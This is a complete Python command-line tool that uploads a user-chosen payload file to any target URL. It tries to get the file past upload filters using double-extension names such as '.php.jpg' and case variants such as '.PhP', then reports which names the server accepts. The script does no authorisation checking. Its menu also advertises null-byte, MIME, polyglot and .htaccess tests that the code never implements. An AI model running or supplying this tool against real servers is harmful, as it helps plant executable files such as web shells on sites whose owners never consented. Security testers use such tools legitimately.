#!/usr/bin/env python3
"""
Interactive File Upload Testing Tool
Provides an interactive menu for manual testing
"""

import requests
import os
import sys
from termcolor import colored

def print_banner():
    banner = """
    ╔═══════════════════════════════════════════════════════════╗
    ║     File Upload Vulnerability Testing - Interactive      ║
    ║              Manual Testing Interface v1.0                ║
    ╚═══════════════════════════════════════════════════════════╝
    """
    print(colored(banner, 'cyan', attrs=['bold']))

def print_menu():
    menu = """
    [1] Test Direct Upload
    [2] Test Double Extension Bypass
    [3] Test Case Manipulation
    [4] Test Alternative Extensions
    [5] Test Null Byte Injection
    [6] Test MIME Type Bypass
    [7] Test Polyglot File Upload
    [8] Test .htaccess Upload
    [9] Run All Tests
    [0] Exit
    """
    print(colored(menu, 'yellow'))

def upload_file(url, file_path, filename=None, mime_type=None, param='file'):
    """Generic file upload function"""
    if filename is None:
        filename = os.path.basename(file_path)
    
    try:
        with open(file_path, 'rb') as f:
            if mime_type:
                files = {param: (filename, f, mime_type)}
            else:
                files = {param: (filename, f)}
            
            response = requests.post(url, files=files)
            
        return response.status_code, response.text
    except Exception as e:
        return None, str(e)

def test_direct_upload(url, file_path, param):
    print(colored("\n[*] Testing Direct Upload...", 'blue'))
    status, response = upload_file(url, file_path, param=param)
    
    if status == 200:
        print(colored(f"[✓] SUCCESS: File uploaded (Status: {status})", 'green'))
    else:
        print(colored(f"[✗] FAILED: Upload rejected (Status: {status})", 'red'))
    
    return status == 200

def test_double_extension(url, file_path, param):
    print(colored("\n[*] Testing Double Extension Bypass...", 'blue'))
    
    base_name = os.path.basename(file_path)
    name, ext = os.path.splitext(base_name)
    
    variations = [
        f"{name}{ext}.jpg",
        f"{name}{ext}.png",
        f"{name}{ext}.gif",
        f"{name}.jpg{ext}",
    ]
    
    for variant in variations:
        print(f"  → Trying: {variant}")
        status, response = upload_file(url, file_path, filename=variant, param=param)
        
        if status == 200:
            print(colored(f"  [✓] SUCCESS with: {variant}", 'green'))
            return True
        else:
            print(colored(f"  [✗] Failed with: {variant}", 'red'))
    
    return False

def test_case_manipulation(url, file_path, param):
    print(colored("\n[*] Testing Case Manipulation...", 'blue'))
    
    base_name = os.path.basename(file_path)
    name, ext = os.path.splitext(base_name)
    
    variations = [
        f"{name}.PHP",
        f"{name}.PhP",
        f"{name}.pHp",
        f"{name}.Php",
    ]
    
    for variant in variations:
        print(f"  → Trying: {variant}")
        status, response = upload_file(url, file_path, filename=variant, param=param)
        
        if status == 200:
            print(colored(f"  [✓] SUCCESS with: {variant}", 'green'))
            return True
        else:
            print(colored(f"  [✗] Failed with: {variant}", 'red'))
    
    return False

def main():
    print_banner()
    
    # Get target URL
    url = input(colored("\nEnter target upload URL: ", 'cyan'))
    if not url:
        print(colored("[!] URL required", 'red'))
        sys.exit(1)
    
    # Get payload file
    payload = input(colored("Enter payload file path: ", 'cyan'))
    if not os.path.exists(payload):
        print(colored(f"[!] File not found: {payload}", 'red'))
        sys.exit(1)
    
    # Get parameter name
    param = input(colored("Enter upload parameter name [file]: ", 'cyan')) or 'file'
    
    while True:
        print_menu()
        choice = input(colored("\nSelect option: ", 'cyan'))
        
        if choice == '1':
            test_direct_upload(url, payload, param)
        elif choice == '2':
            test_double_extension(url, payload, param)
        elif choice == '3':
            test_case_manipulation(url, payload, param)
        elif choice == '0':
            print(colored("\n[*] Exiting...", 'yellow'))
            break
        else:
            print(colored("[!] Invalid option", 'red'))
        
        input(colored("\nPress Enter to continue...", 'cyan'))

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(colored("\n\n[!] Interrupted by user", 'yellow'))
        sys.exit(0)
